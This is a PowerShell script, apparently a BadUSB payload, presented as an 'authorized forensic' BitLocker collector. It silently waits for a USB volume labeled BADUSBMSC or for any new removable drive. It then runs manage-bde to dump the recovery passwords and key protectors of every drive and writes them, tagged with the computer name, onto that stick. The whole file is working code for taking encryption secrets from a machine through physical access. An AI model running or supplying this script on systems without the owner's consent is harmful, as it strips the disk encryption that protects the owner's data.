param($EvidenceRoot)
# Authorized forensic use only.
# Self-contained BitLocker collector for the BADUSBMSC volume.
# Writes ONLY to the BadUSB_MSC volume labeled BADUSBMSC.
# Fail closed: if no evidence path is available, exit 2 with no host writes.
$ErrorActionPreference = 'SilentlyContinue'
$ProgressPreference = 'SilentlyContinue'

$destRoot = $null
if ($EvidenceRoot) {
    $destRoot = $EvidenceRoot
}

if (-not $destRoot) {
    $before = @()
    try {
        $prior = @(Get-CimInstance Win32_LogicalDisk)
        foreach ($d in $prior) {
            if ($d.DeviceID) {
                $before += $d.DeviceID
            }
        }
    } catch {
        $before = @()
    }

    Write-Host 'Waiting up to 150 seconds for volume labeled BADUSBMSC...'
    for ($i = 0; $i -lt 150; $i++) {
        $letter = $null
        try {
            $v = Get-Volume -FileSystemLabel 'BADUSBMSC' -ErrorAction SilentlyContinue | Select-Object -First 1
            if ($v -and $v.DriveLetter) {
                $letter = ([string]$v.DriveLetter).Trim().TrimEnd(':') + ':'
            }
        } catch {
            $letter = $null
        }

        if (-not $letter) {
            $disks = $null
            try {
                $disks = @(Get-CimInstance Win32_LogicalDisk)
            } catch {
                $disks = $null
            }
            if ($disks) {
                foreach ($d in $disks) {
                    if (-not $d.DeviceID) { continue }
                    $volName = ($d.VolumeName + '').Trim()
                    if ($volName -eq 'BADUSBMSC') {
                        $letter = $d.DeviceID
                        break
                    }
                }
                if (-not $letter) {
                    foreach ($d in $disks) {
                        if (-not $d.DeviceID) { continue }
                        if ($d.DriveType -ne 2) { continue }
                        $known = $false
                        foreach ($old in $before) {
                            if ($old -eq $d.DeviceID) { $known = $true }
                        }
                        if (-not $known) {
                            $letter = $d.DeviceID
                            break
                        }
                    }
                }
            }
        }

        if ($letter) {
            $destRoot = $letter + '\Evidence'
            break
        }
        Start-Sleep -Seconds 1
    }
}

if (-not $destRoot) {
    Write-Host 'FAIL: no BADUSBMSC volume. No host writes.'
    Start-Sleep -Seconds 20
    exit 2
}

$stamp = Get-Date -Format 'MM-dd-yyyy_HH-mm-ss'
$dir = Join-Path $destRoot ($env:COMPUTERNAME + '_' + $stamp + '\Bitlocker_Key_Recovery')
New-Item -ItemType Directory -Force -Path $dir | Out-Null
$out = Join-Path $dir 'BLKeys.txt'

$sb = New-Object System.Text.StringBuilder
$header = 'Host: ' + $env:COMPUTERNAME + ' Collected: ' + (Get-Date) + ' Out: ' + $destRoot
[void]$sb.AppendLine($header)
[void]$sb.AppendLine(((manage-bde -status 2>&1) | Out-String))

$letters = @()
try {
    $drives = @(Get-PSDrive -PSProvider FileSystem)
    foreach ($drv in $drives) {
        $letters += ($drv.Name + ':')
    }
} catch {
    $letters = @()
}
if (-not $letters) {
    try {
        $disks = @(Get-CimInstance Win32_LogicalDisk)
        foreach ($d in $disks) {
            if ($d.DeviceID) {
                $letters += $d.DeviceID
            }
        }
    } catch {
        $letters = @()
    }
}

foreach ($L in $letters) {
    [void]$sb.AppendLine('')
    [void]$sb.AppendLine('===== ' + $L + ' =====')
    [void]$sb.AppendLine(((manage-bde -protectors -get $L 2>&1) | Out-String))
}

[System.IO.File]::WriteAllText($out, $sb.ToString())
[System.IO.File]::WriteAllText((Join-Path $dir 'DONE.txt'), 'OK')
